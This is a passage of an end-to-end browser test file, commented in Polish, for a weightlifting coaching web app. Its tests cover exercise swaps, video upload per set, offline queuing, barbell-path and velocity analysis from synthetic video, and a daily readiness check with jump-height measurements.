  assert.match(await p.textContent('#sheet'), /Podobne ćwiczenia/);
  assert.deepEqual(await p.$$eval('#sheet [aria-label="Zamiennik"] [data-to]', b => b.map(x => x.dataset.to)), ['Wiosłowanie hantlem', 'Wiosłowanie na wyciągu', 'Ściąganie drążka wyciągu']);
  await p.fill('#sw-q', 'wiosłowanie sztangą'); await p.waitForSelector('#sw-res [data-to="Bent Row"]');
  assert.match(await p.textContent('#sw-res [data-to="Bent Row"] .ow-a'), /Wiosłowanie sztangą w opadzie/);
  await p.click('#sw-res [data-to="Bent Row"]'); await p.click('#sheet [data-why="Brak sprzętu"]');
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'zamiana-alias.png') }); }
  const n0 = calls.length; await p.click('#sw-ok'); await p.waitForTimeout(100);
  const re = calls.slice(n0).filter(c => c.fn === 'logSet').map(c => c.args[0]);
  assert.equal(re.length, 1);                                                       // seria 1 zapisana przed zamianą idzie jeszcze raz
  assert.deepEqual((({ set, name, swap, done }) => ({ set, name, swap, done }))(re[0]), { set: 1, name: 'Bent Row', swap: 'Dumbbell Incline Bench Row → Bent Row | Brak sprzętu', done: true });
  const n1 = calls.length; await p.click('[data-unswap="1"]'); await p.waitForTimeout(100);
  const back = calls.slice(n1).filter(c => c.fn === 'logSet').map(c => c.args[0]);
  assert.deepEqual(back.map(x => [x.set, x.name, x.swap]), [[1, 'Dumbbell Incline Bench Row', '']]);   // cofnięcie też trafia do Logu
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 8: kamera przy serii, prędkość z urządzenia, komunikat bez sieci ---
const DRIVE = b => b.fn === 'startUpload' ? { uploadId: 'u1', chunk: 4194304, url: null }
  : b.fn === 'uploadChunk' ? { done: true, id: 'f1', link: 'https://drive.google.com/file/d/f1/view' } : null;
const MP4 = { name: 'seria.mp4', mimeType: 'video/mp4', buffer: Buffer.from('x'.repeat(2000)) };

test('Film: kamera przy każdej serii (nie przy rozgrzewce), wgranie do wybranej serii, prędkość z urządzenia', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PRO, api: DRIVE });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('[data-warm="1"]');
  assert.equal(await p.$('.set[data-s="R1"] .cam'), null);
  assert.equal((await p.$$('.set[data-o="1"]:not([data-k="w"]) .cam')).length, 3);
  assert.ok(await p.$('.set.oly .cam'));                                         // boje też
  assert.equal(await p.$('[data-vo]'), null);                                    // nie ma już „Dodaj film” na ćwiczenie
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(80);
  await p.click('.set[data-o="1"][data-s="2"] .cam');
  assert.match(await p.textContent('#sheet-t'), /Film · seria 2/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'film.png') }); }
  await p.fill('#cam-vbt', '0,85'); await p.click('#cam-vsave'); await p.waitForTimeout(80);
  assert.deepEqual((({ set, vbt, done }) => ({ set, vbt, done }))(lastSet(calls)), { set: 2, vbt: 0.85, done: true });
  assert.equal(await p.$eval('.set[data-o="1"][data-s="2"] .cam', b => b.classList.contains('has')), true);
  await p.click('.set[data-o="1"][data-s="2"] .cam');
  assert.deepEqual(await p.$$eval('#sheet input[type=file]', i => i.map(x => [x.id, x.accept, x.getAttribute('capture')])), [['cam-rec', 'video/*', 'environment'], ['cam-file', 'video/*', null]]);   // osobno aparat i wybór pliku
  await p.setInputFiles('#cam-file', { name: 'zdjecie.jpg', mimeType: 'image/jpeg', buffer: Buffer.from('nie film') });   // nie film: komunikat, nic nie idzie do kolejki
  await p.waitForFunction(() => /To nie jest film/.test(document.querySelector('#toast').textContent));
  assert.equal(calls.filter(c => c.fn === 'startUpload').length, 0);
  await p.setInputFiles('#cam-file', MP4); await p.waitForSelector('#sheet', { state: 'hidden' });   // okno zamyka się od razu, film idzie w tle
  await p.waitForFunction(() => /Film wysłany/.test(document.querySelector('#toast').textContent));
  assert.equal(calls.find(c => c.fn === 'startUpload').args[0].set, 2);
  assert.deepEqual(calls.find(c => c.fn === 'logVideo').args[0], { link: 'https://drive.google.com/file/d/f1/view', week: 1, day: 'T1', order: 1, set: 2, name: calls.find(c => c.fn === 'startUpload').args[0].name, date: calls.find(c => c.fn === 'startUpload').args[0].date });
  assert.deepEqual((({ set, vbt, done }) => ({ set, vbt, done }))(lastSet(calls)), { set: 2, vbt: 0.85, done: true });   // film nie kasuje prędkości ani ✓
  // „pend” (żółte) znika, gdy przyjdzie odpowiedź na logVideo: pod obciążeniem chwilę po komunikacie „Film wysłany”
  await p.waitForFunction(() => document.querySelector('.set[data-o="1"][data-s="2"] .cam').className === 'cam has', null, { timeout: 5000 });
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(80);         // ✓ → ✕ zachowuje film
  assert.equal(lastSet(calls).video, 'https://drive.google.com/file/d/f1/view');
  await p.click('.set[data-o="1"][data-s="2"] .cam');
  assert.equal(await p.getAttribute('#sheet a.btn', 'href'), 'https://drive.google.com/file/d/f1/view');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Film: duży plik = karta z rozmiarem i „Jak przyciąć film” przed wysyłką, ponad 1 GB bez „Wyślij”', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PRO, api: DRIVE });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.evaluate(() => { TL.FILM_BIG = 1000; });                               // 2000 B = „duży” (prawdziwy próg: 300 MB)
  await p.click('.set[data-o="1"][data-s="1"] .cam');
  await p.setInputFiles('#cam-file', MP4);
  await p.waitForSelector('#cam-big .bigf');
  assert.match(await p.textContent('#cam-big .bt'), /^Duży film: 1 MB/);
  assert.match(await p.textContent('#cam-big'), /bez Wi‑Fi zużyje ok\. 1 MB/);
  assert.equal(await p.isVisible('#cam-rec'), false);
  assert.equal(await p.$eval('#cam-rec', i => i.parentElement.hidden), true);   // „Nagraj film” schowane: jeden główny przycisk
  assert.equal(await p.getAttribute('#cam-big label.btn', 'for'), 'cam-file');
  assert.equal(await p.$eval('#cam-big details', d => d.open), false);
  await p.click('#cam-big summary'); assert.match(await p.textContent('#cam-big ol'), /Zapisz jako nowy film/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'film-duzy.png') }); }
  assert.equal(calls.filter(c => c.fn === 'startUpload').length, 0);            // nic nie poszło przed decyzją
  await p.click('#bf-go'); await p.waitForSelector('#sheet', { state: 'hidden' });
  await callsOf(calls, 'startUpload', 1);
  // ponad limit: czerwona karta, bez „Wyślij”, instrukcja otwarta, nic do kolejki
  await p.evaluate(() => { TL.FILM_MAX = 1500; });
  await p.click('.set[data-o="1"][data-s="2"] .cam');
  await p.setInputFiles('#cam-file', MP4);
  await p.waitForSelector('#cam-big .bigf.over');
  assert.match(await p.textContent('#cam-big .bt'), /^Za duży film/);
  assert.equal(await p.$('#bf-go'), null);
  assert.equal(await p.$eval('#cam-big details', d => d.open), true);
  assert.equal(await p.$eval('#cam-big label.btn', l => l.classList.contains('p')), true);
  // mały film po dużym: karta znika, przyciski wracają, film idzie od razu
  await p.evaluate(() => { TL.FILM_MAX = 1024 ** 3; TL.FILM_BIG = 300 * 1048576; });
  await p.setInputFiles('#cam-file', MP4); await p.waitForSelector('#sheet', { state: 'hidden' });
  await callsOf(calls, 'startUpload', 2);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Film: bez sieci czytelny komunikat zamiast błędu; tryb PROSTY bez pola prędkości', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: DATA, api: DRIVE });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .cam');
  assert.equal(await p.$('#cam-vbt'), null);
  await ctx.setOffline(true);
  await p.setInputFiles('#cam-file', MP4);
  await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.match(await p.textContent('#toast'), /Brak sieci: film poczeka w telefonie/);
  assert.equal(calls.filter(c => c.fn === 'startUpload').length, 0);
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .cam', b => b.classList.contains('pend')), true);
  assert.match(await p.textContent('#sync'), /filmy w kolejce: 1/);
  await p.click('.set[data-o="1"][data-s="1"] .cam'); await p.waitForSelector('#cam-q .vq');
  assert.match(await p.textContent('#cam-q'), /Film czeka w kolejce \(brak sieci\)/);
  assert.deepEqual(await a11y(p), []);
  await p.click('#sheet [data-close]');
  await ctx.setOffline(false);                                                    // sieć wraca → film wysyła się sam
  await p.waitForFunction(() => /Film wysłany/.test(document.querySelector('#toast').textContent));
  assert.deepEqual(calls.filter(c => /Upload|uploadChunk|logVideo/.test(c.fn)).map(c => c.fn), ['startUpload', 'uploadChunk', 'logVideo']);
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .cam', b => b.classList.contains('pend')), false);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 9: ścieżka sztangi i VBT z filmu ---
const SY = require('./synth');
// talerz narysowany na klatce: ciemny krążek z jasną piastą i paskiem na tle w pasy (żeby dopasowanie wzorca miało fakturę)
const DRAW_PLATE = `(ctx, x, y, R, W, H) => {
  for (let i = 0; i < 24; i++) { ctx.fillStyle = i % 2 ? '#7b8077' : '#969b92'; ctx.fillRect(0, i * H / 24, W, H / 24 + 1); }
  ctx.fillStyle = '#1c1c1c'; ctx.beginPath(); ctx.arc(x, y, R, 0, 7); ctx.fill();
  ctx.fillStyle = '#d0d0d0'; ctx.beginPath(); ctx.arc(x, y, R * 0.25, 0, 7); ctx.fill();
  ctx.fillStyle = '#c8372d'; ctx.fillRect(x - R * 0.8, y - 2, R * 1.6, 4);
}`;

test('Śledzenie talerza: obraz syntetyczny → v max i uniesienie jak w ruchu wzorcowym', async () => {
  const { ctx, p } = await page([], false, { data: OLY });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  const R = 60, PXM = 2 * R / 0.45, dur = 1.5;                                  // ciąg + wejście pod sztangę
  const frames = Array.from({ length: Math.round(dur * 30) + 1 }, (_, k) => { const q = SY.snatchAt(k / 30); return [360 + q.x * PXM, 1000 - q.y * PXM]; });
  const r = await p.evaluate(async ({ frames, R, draw }) => {
    const plate = eval(draw);
    const src = { w: 720, h: 1280, t0: 0, t1: (frames.length - 1) / 30,
      draw: async (c, t, W, H) => { const [x, y] = frames[Math.min(frames.length - 1, Math.round(t * 30))], k = W / 720; plate(c, x * k, y * k, R * k, W, H); } };
    const pts = await track(src, { x: frames[0][0], y: frames[0][1] }, R, null, {});
    const res = TL.analyse(pts, 'R'), out = TL.vbtOut(res);
    return { n: pts.length, reps: res.reps.length, vmax: res.vmax, h: res.h, path: out.path.length, top: Math.max(...pts.map(q => q.y)) };
  }, { frames, R, draw: DRAW_PLATE });
  const vTrue = SY.trueVmax(SY.snatchAt, 0.95);
  assert.equal(r.n, frames.length);
  assert.equal(r.reps, 1);
  assert.ok(Math.abs(r.vmax - vTrue) <= 0.08, `v max ${r.vmax.toFixed(2)} vs ${vTrue.toFixed(2)} m/s`);
  assert.ok(Math.abs(r.h - 96) <= 3, 'uniesienie ' + r.h + ' cm');
  assert.ok(Math.abs(r.top - 0.96) <= 0.02, 'najwyższy punkt ' + r.top.toFixed(3) + ' m');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Okno kamery: „Film + ścieżka + VBT” na nagranym pliku → wynik, zapis analizy i filmu', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: OLY, api: DRIVE });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await rate(p, 1, 'S');
  await p.click('.set[data-s="1"] .cam'); await p.click('#sheet [data-m="vbt"]');
  assert.equal(await p.isVisible('#cam-tip'), true);
  // film 360×640 nagrany w przeglądarce: 0,5 s bezruchu, potem ciąg jak w ruchu wzorcowym (talerz r = 30 px)
  await p.evaluate(async ({ draw, pos }) => {
    const plate = eval(draw), c = document.createElement('canvas'); c.width = 360; c.height = 640;
    const g = c.getContext('2d'), rec = new MediaRecorder(c.captureStream(30), { mimeType: 'video/webm;codecs=vp8' }), parts = [];
    rec.ondataavailable = e => parts.push(e.data);
    const done = new Promise(r => rec.onstop = r);
    plate(g, pos[0][0], pos[0][1], 30, 360, 640); rec.start();
    const t0 = performance.now();
    await new Promise(res => { const step = () => { const k = Math.min(pos.length - 1, Math.floor((performance.now() - t0) / 1000 * 30));
      plate(g, pos[k][0], pos[k][1], 30, 360, 640); if (k >= pos.length - 1) res(); else requestAnimationFrame(step); }; step(); });
    rec.stop(); await done;
    const dt = new DataTransfer(); dt.items.add(new File([new Blob(parts, { type: 'video/webm' })], 'rwanie.webm', { type: 'video/webm' }));
    const inp = document.querySelector('#cam-file'); inp.files = dt.files; inp.dispatchEvent(new Event('change', { bubbles: true }));
  }, { draw: DRAW_PLATE, pos: Array.from({ length: 61 }, (_, k) => { const q = SY.snatchAt(Math.max(0, k / 30 - 0.5)); return [180 + q.x * 133.3, 520 - q.y * 133.3]; }) });
  await p.waitForFunction(() => /dotknij talerza/.test(document.querySelector('#vhint').textContent), null, { timeout: 15000 });
  const box = await p.$eval('#vc', c => ({ k: c.getBoundingClientRect().width / c.width }));
  // jedno dotknięcie blisko środka (nie w punkt): brzeg talerza (r = 30 px) znajduje się sam (15.12.2026)
  await p.click('#vc', { position: { x: 188 * box.k, y: 514 * box.k } });
  assert.match(await p.textContent('#vhint'), /Talerz (5[8-9]|6[0-3]) px = 450 mm · kamera z boku\. Nie pasuje\? Przeciągnij/);
  // przeciągnięcie „+” przesuwa talerz (i z powrotem na miejsce)
  const rc = await p.$eval('#vc', c => { const b = c.getBoundingClientRect(); return { x: b.left, y: b.top }; }), at = (x, y) => [rc.x + x * box.k, rc.y + y * box.k];
  await p.mouse.move(...at(180, 520)); await p.mouse.down(); await p.mouse.move(...at(200, 520), { steps: 4 }); await p.mouse.up();
  assert.match(await p.textContent('#vhint'), /Talerz \d+ px = 450 mm · kamera z boku\. Dotknij „Analizuj”/);
  await p.mouse.move(...at(200, 520)); await p.mouse.down(); await p.mouse.move(...at(180, 520), { steps: 4 }); await p.mouse.up();
  await p.click('#vgo');
  await p.waitForSelector('#vsave', { timeout: 60000 });
  const m = await p.$$eval('.metric b', b => b.map(x => parseFloat(x.textContent.replace(',', '.'))));
  assert.ok(m[0] > 1.2 && m[0] < 3.2, 'v max ' + m[0]);                          // nagranie w czasie rzeczywistym: tylko rząd wielkości
  assert.ok(m[1] > 80 && m[1] < 112, 'uniesienie ' + m[1]);
  assert.ok(await p.$('#vres svg.path .trace'));
  assert.match(await p.textContent('#vhint'), /^Gotowe: \d+ klatek, start ruchu po 0,\d s, /);   // 0,5 s bezruchu przycięte
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'vbt.png'), fullPage: false }); }
  await p.click('#vsave'); await p.waitForSelector('#sheet', { state: 'hidden', timeout: 15000 });
  for (const t0 = Date.now(); !calls.some(c => c.fn === 'logSet' && c.args[0].path) && Date.now() - t0 < 5000;) await new Promise(z => setTimeout(z, 20));   // zapis analizy dochodzi po zamknięciu okna
  const sets = calls.filter(c => c.fn === 'logSet').map(c => c.args[0]);
  const an = sets.find(s => s.path), last = sets[sets.length - 1];
  assert.ok(an, 'brak zapisu analizy (logSet z path)');
  assert.ok(an.vbt > 1.2 && an.vbtPeak >= an.vbt && an.height > 80 && JSON.parse(an.path).length > 5);
  assert.deepEqual((({ ocena, rpe, done }) => ({ ocena, rpe, done }))(an), { ocena: 'S', rpe: 8, done: true });   // ocena boju zachowana
  await p.waitForFunction(() => /Film wysłany/.test(document.querySelector('#toast').textContent), null, { timeout: 15000 });
  assert.equal(calls.find(c => c.fn === 'logVideo').args[0].link, 'https://drive.google.com/file/d/f1/view');
  assert.equal(last.path, an.path);                                              // film nie kasuje analizy
  await p.click('.set[data-s="1"] .cam');
  assert.match(await p.textContent('.saved'), /Zapisana analiza: v max/);
  assert.ok(await p.$('.saved svg.path'));
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 10: dyspozycja dnia ---
const HIST = Object.assign({}, PRO, { readiness: [1, 2, 3, 4, 5, 6].map(i => ({ id: 'robert|2026-09-0' + i, klient: 'robert', data: '2026-09-0' + i, cmj_sr: 40, hooper_suma: 12, vbt_test: 1, werdykt: 'Dobra dyspozycja' })) });
const hooper = async (p, v) => { for (const q of ['sen', 'stres', 'zmeczenie', 'bolesnosc']) await p.click(`#dysp .scale[data-q="${q}"] [data-v="${v}"]`); };

test('Dyspozycja: ankieta, skoki i prędkość → werdykt wg progów, zapis, baner na treningu', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: HIST });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  assert.match(await p.textContent('#go-dysp'), /Nie zmierzono dziś/);
  await p.click('#go-dysp'); await p.waitForSelector('#dysp .verdict');
  assert.equal(await p.getAttribute('#nav [data-tab="dysp"]', 'aria-current'), 'page');
  assert.equal(await p.textContent('.verdict h2'), 'Brak pomiaru');
  // historia: ostatnie zapisane dni pod formularzem (najnowszy na górze)
  assert.equal(await p.$$eval('#dysp .rhist .kv', k => k.length), 6);
  assert.match(await p.$eval('#dysp .rhist .kv', k => k.textContent), /06\.09 · Dobra dyspozycja.*ankieta 12 · CMJ 40 cm · 1 m\/s/);
  // sen ma odwrócony widok (7 = bardzo dobry), zapis bez zmian (1 = dobrze): przycisk „7” zapisuje 1; pozostałe pytania wprost
  const scale = q => p.$$eval(`#dysp .scale[data-q="${q}"] button`, b => b.map(x => x.textContent + '→' + x.dataset.v).join(' '));
  assert.equal(await scale('sen'), '1→7 2→6 3→5 4→4 5→3 6→2 7→1');
  assert.equal(await scale('stres'), '1→1 2→2 3→3 4→4 5→5 6→6 7→7');
  assert.match(await p.textContent('#dysp'), /Sen: wyżej = lepiej/);
  await p.click('#dysp .scale[data-q="sen"] button:text-is("7")');
  assert.equal(await p.getAttribute('#dysp .scale[data-q="sen"] [data-v="1"]', 'aria-pressed'), 'true');
  await hooper(p, 4);                                                           // suma 16 = średnia 12 + 4 → uwaga
  assert.equal(await p.textContent('.verdict h2'), 'Uwaga');
  for (const i of [0, 1, 2]) { await p.fill(`#dysp input[data-j="${i}"]`, '38'); await p.press(`#dysp input[data-j="${i}"]`, 'Tab'); }
  assert.equal(await p.textContent('.verdict h2'), 'Uwaga');                    // dwa pomarańczowe
  assert.match(await p.textContent('.verdict'), /CMJ -5% vs Twoja średnia \(38 vs 40 cm\)/);
  await p.fill('#rd-vbt', '0,9'); await p.press('#rd-vbt', 'Tab');
  assert.equal(await p.textContent('.verdict h2'), 'Zmęczenie');                // czerwony + pomarańczowe
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'dyspozycja.png'), fullPage: true }); }
  await p.click('#rd-save'); await p.waitForTimeout(100);
  const s = calls.find(c => c.fn === 'saveDyspozycja').args[0];
  assert.deepEqual({ cmj: s.cmj, cmjAvg: s.cmjAvg, hooper: s.hooper, vbt: s.vbt, verdict: s.verdict, n: s.reasons.length },
    { cmj: [38, 38, 38], cmjAvg: 38, hooper: { sen: 4, stres: 4, zmeczenie: 4, bolesnosc: 4, suma: 16 }, vbt: 0.9, verdict: 'Zmęczenie', n: 3 });
  assert.match(s.date, /^\d{4}-\d{2}-\d{2}$/);
  await p.click('#nav [data-tab="trening"]');
  assert.match(await p.textContent('#go-dysp'), /Zmęczenie.*Napisz do trenera/);
  assert.equal(await p.$eval('#go-dysp', b => b.className), 'ready lv-bad');
  await p.reload(); await p.waitForSelector('.set');                            // dzisiejsze pomiary zostają w telefonie
  await p.click('#nav [data-tab="dysp"]');
  // po zapisie: werdykt na górze, ankieta i skoki zwinięte do jednej linii z „Edytuj”
  assert.match(await p.textContent('#dysp .dsum'), /Ankieta 16 · CMJ 38 cm · 0,9 m\/s/);
  assert.equal(await p.$('#dysp .scale'), null);
  await p.click('#rd-edit');
  assert.equal(await p.inputValue('#rd-vbt'), '0,9');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Dyspozycja: bez sieci zapis czeka w kolejce i baner działa; bez historii „Zbieram Twoją średnią” zamiast oceny', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.click('#nav [data-tab="dysp"]'); await hooper(p, 7);
  assert.equal(await p.textContent('.verdict h2'), 'Zbieram Twoją średnią');     // brak historii ≠ dobra dyspozycja
  assert.equal(await p.$eval('.verdict', e => e.className.trim()), 'verdict lv-none');
  assert.match(await p.textContent('.verdict'), /0\/5 pomiarów/);
  await p.click('#rd-save'); await p.waitForTimeout(200);
  assert.deepEqual(await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')).map(x => x.fn)), ['saveDyspozycja']);
  assert.match(await p.textContent('.verdict'), /1\/5 pomiarów/);
  await p.goto(base); await p.waitForSelector('.set');
  assert.match(await p.textContent('#go-dysp'), /Zbieram Twoją średnią.*1\/5/);
  assert.equal(await p.$eval('#go-dysp', b => b.className), 'ready lv-none');
  await ctx.close();
});

test('Dyspozycja: skok odstający > 8% od mediany → komunikat, wykluczenie ze średniej, zapis oznaczony; układ 360 i 412 px', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: HIST, scheme: 'dark' });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="dysp"]'); await hooper(p, 3);
  for (const [i, v] of [[0, '41,7'], [1, '45,9'], [2, '41,1']]) { await p.fill(`#dysp input[data-j="${i}"]`, v); await p.press(`#dysp input[data-j="${i}"]`, 'Tab'); }
  assert.match(await p.textContent('#dysp .hint'), /Skok 2 odstaje o ponad 8% od mediany \(41,7 cm\)/);
  await p.click('#dysp [data-ex="1"]');
  assert.match(await p.$$eval('#dysp .card', c => c[1].textContent), /bez wykluczonych\)\s*41,4 cm/);
  assert.equal(await p.$('#dysp .hint[role=alert]'), null);
  for (const w of [360, 412]) {                                                  // werdykt w przepływie: nie nachodzi na ankietę
    await p.setViewportSize({ width: w, height: 800 });
    const [v, a, last, over] = await p.evaluate(() => { const v = document.querySelector('#dysp .verdict'), c = document.querySelector('#dysp .card');
      return [v.getBoundingClientRect(), c.getBoundingClientRect(), v.lastElementChild.getBoundingClientRect(), v.scrollHeight - v.clientHeight]; });
    assert.ok(a.top - v.bottom >= 16, w + ' px: odstęp ' + (a.top - v.bottom));
    assert.ok(over <= 1 && last.bottom <= v.bottom, w + ' px: treść werdyktu wychodzi poza kartę');         // karta rośnie z treścią (17.10: nachodziła na ankietę)
    assert.equal(await p.$eval('#dysp .verdict li', li => getComputedStyle(li).color === getComputedStyle(document.querySelector('#dysp .verdict p')).color || getComputedStyle(li).opacity === '1'), true);
    assert.equal(await p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), true);
  }
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.setViewportSize({ width: 360, height: 800 }); await p.evaluate(() => window.scrollTo(0, 0)); await p.screenshot({ path: path.join(SCREENS, 'dyspozycja-360-ciemny.png'), fullPage: false }); }
  await p.click('#rd-save'); await p.waitForTimeout(100);
  const s = calls.find(c => c.fn === 'saveDyspozycja').args[0];
  assert.deepEqual({ cmj: s.cmj, cmjAvg: s.cmjAvg, excl: s.excl }, { cmj: [41.7, 45.9, 41.1], cmjAvg: 41.4, excl: [false, true, false] });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Dyspozycja: pomyłka w skoku (0,4 zamiast 24) → poprawka w polu przed i po zapisie', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: HIST });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="dysp"]'); await hooper(p, 3);
  const jump = async (i, v) => { await p.fill(`#dysp input[data-j="${i}"]`, v); await p.press(`#dysp input[data-j="${i}"]`, 'Tab'); };
  for (const [i, v] of [[0, '25,1'], [1, '23,5'], [2, '0,4']]) await jump(i, v);
  assert.match(await p.textContent('#dysp .hint'), /^Skok 3 odstaje .*dotknij pola i popraw wynik/);
  await jump(2, '24,1');
  assert.equal(await p.$('#dysp .hint[role=alert]'), null);
  assert.match(await p.$$eval('#dysp .card', c => c[1].textContent), /Średnia dziś\s*24,2 cm/);
  await p.click('#rd-save'); await p.waitForTimeout(100);
  assert.deepEqual(calls.filter(c => c.fn === 'saveDyspozycja').pop().args[0].cmj, [25.1, 23.5, 24.1]);
  await p.click('#rd-edit'); await jump(2, '24,3');                               // po zapisie: Edytuj → poprawka → Zapisz zmiany
  await p.click('#rd-save'); await p.waitForTimeout(100);
  const s = calls.filter(c => c.fn === 'saveDyspozycja').pop().args[0];
  assert.deepEqual({ cmj: s.cmj, cmjAvg: s.cmjAvg }, { cmj: [25.1, 23.5, 24.3], cmjAvg: 24.3 });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('CMJ z filmu: instrukcja, odbicie i lądowanie → czas lotu → wysokość, klatkaż, zapis jako skok, film na Dysk', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PRO, api: DRIVE });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="dysp"]');
  for (const [i, v] of [[0, '26,7'], [1, '23,5'], [2, '0,4']]) { await p.fill(`#dysp input[data-j="${i}"]`, v); await p.press(`#dysp input[data-j="${i}"]`, 'Tab'); }
  await p.click('#cmj-vid');
  assert.match(await p.textContent('.cmj-how'), /pierwsza klatka, na której oba palce są już nad podłożem/);
  assert.equal(await p.$$eval('svg.cmj-ex', e => e.length), 2);
  await p.evaluate(() => { TL.FILM_BIG = 1000; });                               // film skoku „duży”: dopisek przy „Wyślij film trenerowi”
  await p.evaluate(async () => {                                                // krótki film nagrany w przeglądarce (treść bez znaczenia)
    const c = document.createElement('canvas'); c.width = 160; c.height = 120; const g = c.getContext('2d');
    const rec = new MediaRecorder(c.captureStream(30), { mimeType: 'video/webm;codecs=vp8' }), parts = [];
    rec.ondataavailable = e => parts.push(e.data); const done = new Promise(r => rec.onstop = r);
    rec.start(); const t0 = performance.now();
    await new Promise(res => { const step = () => { const t = performance.now() - t0; g.fillStyle = '#888'; g.fillRect(0, 0, 160, 120); g.fillStyle = '#111'; g.fillRect(20 + t / 20, 40, 20, 40); t > 1500 ? res() : requestAnimationFrame(step); }; step(); });
    rec.stop(); await done;
    const dt = new DataTransfer(); dt.items.add(new File([new Blob(parts, { type: 'video/webm' })], 'skok.webm', { type: 'video/webm' }));
    const inp = document.querySelector('#cmj-file'); inp.files = dt.files; inp.dispatchEvent(new Event('change', { bubbles: true }));
  });
  await p.waitForFunction(() => { const v = document.querySelector('#cmj-v'); return v && isFinite(v.duration) && v.readyState >= 2; }, null, { timeout: 15000 });
  assert.match(await p.textContent('#cmj-stage .det'), /Nie odczytałem klatkażu/);           // webm bez moov
  assert.deepEqual(await p.$$eval('#cmj-fps option', o => o.map(x => x.value)), ['30', '60', '120', '200', '240']);
  assert.deepEqual(await p.$$eval('#sheet [data-step]', b => b.map(x => [x.getAttribute('aria-label'), !!x.querySelector('svg.ik')])), [['5 klatek wstecz', true], ['klatka wstecz', true], ['klatka dalej', true], ['5 klatek dalej', true]]);
  const seek = async f => { await p.evaluate(x => new Promise(res => { const v = document.querySelector('#cmj-v'), s = document.querySelector('#cmj-s'); v.addEventListener('seeked', res, { once: true }); s.value = x; s.dispatchEvent(new Event('input')); setTimeout(res, 2000); }), f); };
  assert.equal(await p.isDisabled('#cmj-save'), true);
  await seek(200); await p.click('#cmj-k');
  await seek(600); await p.click('#cmj-l');
  const t = await p.evaluate(() => { const v = document.querySelector('#cmj-v'); return v.currentTime; });
  const kv = await p.$$eval('#cmj-out .kv b', b => b.map(x => parseFloat(x.textContent.replace(',', '.'))));
  assert.ok(Math.abs(kv[1] - t) < 0.002 && kv[1] > kv[0]);
  assert.match(await p.textContent('#cmj-big'), /^Film ma \d+ MB: bez Wi‑Fi wysyłka zużyje/);
  assert.equal(await p.isDisabled('#cmj-send'), false);
  const flight = kv[1] - kv[0], h = 1.22625 * flight * flight * 100;
  assert.ok(Math.abs(parseFloat((await p.textContent('#cmj-h')).replace(',', '.')) - h) <= 0.3, 'wysokość ' + h.toFixed(1));   // czasy na ekranie zaokrąglone do 0,001 s
  assert.deepEqual(await a11y(p), []);
  // wszystkie skoki wpisane → domyślnie ten najdalej od mediany (pomyłka 0,4); wybór skoku zmienia cel zapisu
  assert.equal(await p.textContent('#cmj-slot [aria-pressed="true"]'), 'Skok 3 · 0,4');
  await p.click('#cmj-slot [data-slot="0"]');
  assert.equal(await p.textContent('#cmj-save'), 'Zapisz jako skok 1');
  const shown = (await p.textContent('#cmj-h')).trim();
  if (h <= 90) {
    await p.click('#cmj-save'); assert.equal(await p.inputValue('#dysp input[data-j="0"]'), shown);
    await p.waitForFunction(() => /Film skoku 1 wysłany/.test(document.querySelector('#toast').textContent), null, { timeout: 5000 });
    assert.equal(calls.find(c => c.fn === 'startUpload').args[0].kind, 'cmj');
